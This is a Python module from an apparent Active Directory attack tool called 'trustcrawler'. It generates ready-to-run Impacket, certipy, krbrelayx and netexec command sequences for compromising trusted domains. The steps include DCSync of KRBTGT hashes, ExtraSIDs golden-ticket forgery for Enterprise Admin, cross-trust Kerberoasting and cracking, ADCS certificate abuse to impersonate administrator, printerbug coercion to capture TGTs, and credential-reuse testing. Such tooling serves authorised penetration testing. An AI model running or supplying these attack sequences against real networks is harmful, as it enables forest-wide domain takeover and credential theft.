"""Impacket suite command templates for Linux toolset."""

from __future__ import annotations

from typing import TYPE_CHECKING

if TYPE_CHECKING:
    from trustcrawler.analyser.models import Trust


def extrasids_golden(trust: Trust) -> list[dict]:
    """ExtraSIDs golden ticket commands using Impacket."""
    source = trust.source_domain.lower()
    target = trust.target_domain.lower()
    target_sid = trust.target_sid or "S-1-5-21-<TARGET-DOMAIN-SID>"

    return [
        {
            "step": 1,
            "title": f"DCSync the KRBTGT hash from {source}",
            "prereq": f"Domain Admin access on {source}",
            "command": (
                f"secretsdump.py '{source}/ADMIN:PASSWORD@{source.split('.')[0]}-dc.{source}'"
                f" -just-dc-user '{trust.target_netbios or source.split('.')[0]}\\krbtgt'"
            ),
            "notes": [
                "Replace ADMIN:PASSWORD with your DA credentials.",
                "You can also use -hashes :NTHASH for pass-the-hash.",
            ],
        },
        {
            "step": 2,
            "title": "Forge golden ticket with ExtraSIDs",
            "prereq": "KRBTGT NTLM hash from step 1",
            "command": (
                f"ticketer.py -nthash <KRBTGT_HASH> -domain-sid <{source.upper()}-SID>"
                f" -domain {source}"
                f" -extra-sid {target_sid}-519"
                f" Administrator"
            ),
            "notes": [
                f"The -extra-sid value is the Enterprise Admins SID of {target}: {target_sid}-519",
                "If AES is required: use -aesKey <AES256_KEY> instead of -nthash.",
            ],
        },
        {
            "step": 3,
            "title": "Use the forged ticket",
            "prereq": "Golden ticket from step 2",
            "command": (
                "export KRB5CCNAME=Administrator.ccache\n"
                f"psexec.py -k -no-pass {source}/Administrator@{target.split('.')[0]}-dc.{target}"
            ),
            "notes": [
                "Ensure your /etc/krb5.conf has the target domain's KDC configured.",
                "You may need to add the DC hostname to /etc/hosts.",
            ],
        },
    ]


def sid_history(trust: Trust) -> list[dict]:
    """SID history injection commands using Impacket."""
    source = trust.source_domain.lower()
    target_sid = trust.target_sid or "S-1-5-21-<TARGET-SID>"

    return [
        {
            "step": 1,
            "title": f"DCSync KRBTGT from {source}",
            "prereq": f"Domain Admin on {source}",
            "command": (
                f"secretsdump.py '{source}/ADMIN:PASSWORD@DC-IP'"
                f" -just-dc-user 'krbtgt'"
            ),
        },
        {
            "step": 2,
            "title": "Forge ticket with SID history",
            "command": (
                f"ticketer.py -nthash <KRBTGT_HASH> -domain-sid <{source.upper()}-SID>"
                f" -domain {source}"
                f" -extra-sid {target_sid}-519"
                f" Administrator"
            ),
            "notes": [
                "Functionally similar to ExtraSIDs golden ticket.",
            ],
        },
    ]


def foreign_membership(trust: Trust) -> list[dict]:
    """Foreign group membership enumeration commands."""
    target = trust.target_domain.lower()

    return [
        {
            "step": 1,
            "title": f"Enumerate foreign group memberships in {target}",
            "command": (
                f"# Using ldapsearch via ldap3 or manual LDAP query:\n"
                f"# Base: CN=ForeignSecurityPrincipals,DC={',DC='.join(target.split('.'))}\n"
                f"# Filter: (objectClass=foreignSecurityPrincipal)\n"
                f"# Then resolve group membership for each principal\n"
                f"\n"
                f"# Or use pywerview:\n"
                f"pywerview get-foreigngroupmember -t {target} --dc-ip DC-IP"
            ),
        },
    ]


def cross_kerberoast(trust: Trust) -> list[dict]:
    """Cross-trust Kerberoasting commands.

    Single-step GetUserSPNs -target-domain fails in practice because:
    - RC4 is often disabled on modern DCs (KDC_ERR_ETYPE_NOSUPP)
    - Anonymous SMB for hostname lookup is blocked
    - -dc-ip is ignored in cross-domain mode

    Working approach: get AES key -> get TGT -> request TGS per SPN.
    Requires krb5.conf with KDC entries for both domains.
    """
    source = trust.source_domain.lower()
    target = trust.target_domain.lower()
    source_short = source.split(".")[0].upper()

    # Build SPN list from collected data
    spn_lines = ""
    if hasattr(trust, "spn_targets") and trust.spn_targets:
        for spn in trust.spn_targets:
            spn_lines += f"#   {spn.spn}  ({spn.samaccountname})\n"
    else:
        spn_lines = "#   <SPN>  (enumerate with step 2)\n"

    return [
        {
            "step": 1,
            "title": f"Get AES key for your user (RC4 often disabled)",
            "prereq": f"DCSync or DA access on {source}",
            "command": (
                f"secretsdump.py '{source_short}/USER@<SOURCE-DC-IP>'"
                f" -hashes :NTHASH"
                f" -just-dc-user '{source_short}\\USER'"
            ),
            "notes": [
                "Grab the aes256-cts-hmac-sha1-96 key from the output.",
                "Needed because many DCs reject RC4 for Kerberos pre-auth.",
                "If you already have the AES key or a password, skip this step.",
            ],
        },
        {
            "step": 2,
            "title": f"Enumerate SPNs in {target} via LDAP",
            "command": (
                f"GetUserSPNs.py -target-domain {target}"
                f" '{source}/USER' -hashes :NTHASH"
                f" -dc-ip <TARGET-DC-IP>"
            ),
            "notes": [
                "This uses NTLM auth cross-trust for LDAP enumeration only.",
                f"Point -dc-ip at the {target} DC (NTLM forwarded via trust).",
                "Note: the TGS request will fail — that's expected. Just grab the SPN list.",
                "Discovered SPNs:\n" + spn_lines,
            ],
        },
        {
            "step": 3,
            "title": "Get TGT using AES key",
            "prereq": "AES256 key from step 1",
            "command": (
                f"getTGT.py {source}/USER"
                f" -aesKey <AES256_KEY>"
                f" -dc-ip <SOURCE-DC-IP>"
            ),
            "notes": [
                "Saves ticket as USER.ccache.",
            ],
        },
        {
            "step": 4,
            "title": "Request TGS for each SPN (cross-trust)",
            "prereq": "TGT from step 3 + krb5.conf configured",
            "command": (
                f"export KRB5CCNAME=USER.ccache\n"
                f"getST.py -spn <SPN> -k -no-pass"
                f" {source}/USER"
            ),
            "notes": [
                "Do NOT use -dc-ip here — let krb5.conf route to the correct KDC.",
                f"Run once per SPN from step 2.",
                "Saves TGS as USER@SPN@REALM.ccache.",
                "Requires /etc/krb5.conf with KDC entries for both domains:\n"
                f"  [{source.upper()}] kdc = <SOURCE-DC-IP>\n"
                f"  [{target.upper()}] kdc = <TARGET-DC-IP>",
            ],
        },
        {
            "step": 5,
            "title": "Extract hashes and crack",
            "prereq": "TGS ccache files from step 4",
            "command": (
                "# Convert ccache to hashcat format:\n"
                "ticketConverter.py USER@SPN@REALM.ccache ticket.kirbi\n"
                "# Or extract hash directly with:\n"
                "python3 -c \"\n"
                "from impacket.krb5.ccache import CCache\n"
                "from impacket.krb5.asn1 import Ticket\n"
                "from pyasn1.codec.der import decoder\n"
                "import binascii\n"
                "cc = CCache.loadFile('USER@SPN@REALM.ccache')\n"
                "for c in cc.credentials:\n"
                "    tgs = c.toTGS()\n"
                "    t = decoder.decode(tgs['KDC_REP'], asn1Spec=decoder.decode(tgs['KDC_REP'])[0])\n"
                "    # Use john or hashcat on the .kirbi\n"
                "\""
            ),
            "notes": [
                "hashcat -m 19700 for AES256 (most likely), -m 13100 for RC4.",
                "AES tickets are harder to crack — use good wordlists + rules.",
            ],
        },
    ]


def cross_adcs(trust: Trust) -> list[dict]:
    """Cross-trust ADCS abuse commands."""
    source = trust.source_domain.lower()
    target = trust.target_domain.lower()

    return [
        {
            "step": 1,
            "title": f"Enumerate vulnerable cert templates in {target}",
            "command": (
                f"certipy find -u 'USER@{source}' -p 'PASSWORD'"
                f" -dc-ip <TARGET-DC-IP> -vulnerable"
            ),
            "notes": [
                "Look for templates that allow enrollment from foreign principals.",
                "ESC1: Client auth + enrollee supplies subject + foreign enrollment.",
            ],
        },
        {
            "step": 2,
            "title": "Request certificate from vulnerable template",
            "prereq": "Vulnerable template identified in step 1",
            "command": (
                f"certipy req -u 'USER@{source}' -p 'PASSWORD'"
                f" -dc-ip <TARGET-DC-IP>"
                f" -ca <CA-NAME> -template <TEMPLATE-NAME>"
                f" -upn administrator@{target}"
            ),
        },
        {
            "step": 3,
            "title": "Authenticate with the certificate",
            "prereq": "Certificate from step 2",
            "command": (
                f"certipy auth -pfx administrator.pfx -dc-ip <TARGET-DC-IP>"
            ),
        },
    ]


def tgt_delegation(trust: Trust) -> list[dict]:
    """TGT delegation / unconstrained delegation abuse."""
    target = trust.target_domain.lower()

    return [
        {
            "step": 1,
            "title": f"Find unconstrained delegation servers in {target}",
            "command": (
                f"findDelegation.py '{target}/USER:PASSWORD'"
                f" -dc-ip <TARGET-DC-IP> -target-domain {target}"
            ),
            "notes": [
                "Look for servers with TRUSTED_FOR_DELEGATION flag.",
            ],
        },
        {
            "step": 2,
            "title": "Coerce authentication to capture TGT",
            "prereq": "Control of an unconstrained delegation server",
            "command": (
                f"# Start listener on the unconstrained delegation server\n"
                f"krbrelayx.py -aesKey <SERVER_AES_KEY>\n"
                f"\n"
                f"# Coerce authentication from a DC:\n"
                f"printerbug.py '{target}/USER:PASSWORD'@<TARGET-DC>"
                f" <UNCONSTRAINED-SERVER>"
            ),
        },
    ]


def config_partition(trust: Trust) -> list[dict]:
    """Configuration partition abuse commands."""
    source = trust.source_domain.lower()

    return [
        {
            "step": 1,
            "title": "Enumerate Configuration partition access",
            "command": (
                f"# DA of any domain in the forest can modify Configuration:\n"
                f"secretsdump.py '{source}/ADMIN:PASSWORD@FOREST-ROOT-DC'"
                f" -just-dc-ntlm"
            ),
            "notes": [
                "Configuration partition is forest-wide.",
                "Can add new certificate templates, modify sites/services.",
                "Consider ADCS persistence via new templates.",
            ],
        },
    ]


def shadow_principals(trust: Trust) -> list[dict]:
    """PAM trust shadow principal enumeration."""
    target = trust.target_domain.lower()

    return [
        {
            "step": 1,
            "title": "Enumerate shadow principals",
            "command": (
                f"# LDAP query to Configuration partition:\n"
                f"# Base: CN=Shadow Principal Configuration,CN=Services,"
                f"CN=Configuration,DC={',DC='.join(target.split('.'))}\n"
                f"# Filter: (objectClass=msDS-ShadowPrincipal)\n"
                f"# Attributes: msDS-ShadowPrincipalSid, member"
            ),
            "notes": [
                "Shadow principals map bastion forest users to production forest groups.",
                "msDS-ShadowPrincipalSid shows which group is being shadowed.",
            ],
        },
    ]


def password_reuse(trust: Trust) -> list[dict]:
    """Cross-trust password reuse testing commands."""
    source = trust.source_domain.lower()
    target = trust.target_domain.lower()

    # Build account list from collected data
    acct_lines = ""
    if hasattr(trust, "shared_accounts") and trust.shared_accounts:
        for acct in trust.shared_accounts[:10]:
            acct_lines += f"#   {acct.samaccountname}\n"
        if len(trust.shared_accounts) > 10:
            acct_lines += f"#   ... +{len(trust.shared_accounts) - 10} more\n"

    return [
        {
            "step": 1,
            "title": f"Test credential reuse against {target}",
            "command": (
                f"netexec smb <TARGET-DC-IP>"
                f" -u users.txt -p passwords.txt --no-bruteforce"
                f" -d {target}"
            ),
            "notes": [
                "Use --no-bruteforce to pair each user with its own password (1:1).",
                "Build users.txt from the matching accounts list below.",
                "Use passwords/hashes obtained from the source domain.",
                "Matching accounts:\n" + acct_lines,
            ],
        },
        {
            "step": 2,
            "title": "Alternative: test with NT hash",
            "command": (
                f"netexec smb <TARGET-DC-IP>"
                f" -u USERNAME -H NTHASH"
                f" -d {target}"
            ),
            "notes": [
                "Test individual accounts with their NT hash from the source domain.",
                f"If the user reused their password, the hash works on {target} too.",
            ],
        },
    ]


def bloodhound_collect(trust: Trust) -> list[dict]:
    """Cross-trust BloodHound collection via bloodhound-python.

    Key: -u must be 'USER@source.domain' so NTLM auth goes to the source
    DC via the trust. Using just 'USER' makes it auth as target\\USER which fails.
    """
    source = trust.source_domain.lower()
    target = trust.target_domain.lower()

    return [
        {
            "step": 1,
            "title": f"Collect BloodHound data from {target}",
            "command": (
                f"bloodhound-python -d {target}"
                f" -u 'USER@{source}'"
                f" --hashes LMHASH:NTHASH"
                f" -ns <SOURCE-DC-IP>"
                f" -c All --dns-tcp --zip"
            ),
            "notes": [
                f"IMPORTANT: -u must include @{source} for cross-trust NTLM auth.",
                f"Without it, bloodhound-python tries to auth as {target}\\USER which fails.",
                "Replace --hashes with -p PASSWORD if using a password.",
                "-ns points at the SOURCE DC for DNS (it knows target DC hostnames).",
                "--dns-tcp ensures DNS works through proxychains/SOCKS.",
                "Collects: users, groups, computers, sessions, ACLs, GPOs, OUs, trusts.",
            ],
        },
        {
            "step": 2,
            "title": "Alternative: lighter collection",
            "command": (
                f"bloodhound-python -d {target}"
                f" -u 'USER@{source}'"
                f" --hashes LMHASH:NTHASH"
                f" -ns <SOURCE-DC-IP>"
                f" -c Group,ACL,ObjectProps,Trust --dns-tcp --zip"
            ),
            "notes": [
                "Skip session/local admin enum if too slow or noisy.",
                "Group+ACL is the minimum for attack path analysis.",
            ],
        },
    ]


# Registry of all command generators
IMPACKET_COMMANDS = {
    "extrasids_golden": extrasids_golden,
    "sid_history": sid_history,
    "foreign_membership": foreign_membership,
    "cross_kerberoast": cross_kerberoast,
    "cross_adcs": cross_adcs,
    "tgt_delegation": tgt_delegation,
    "config_partition": config_partition,
    "shadow_principals": shadow_principals,
    "bloodhound_collect": bloodhound_collect,
    "password_reuse": password_reuse,
}
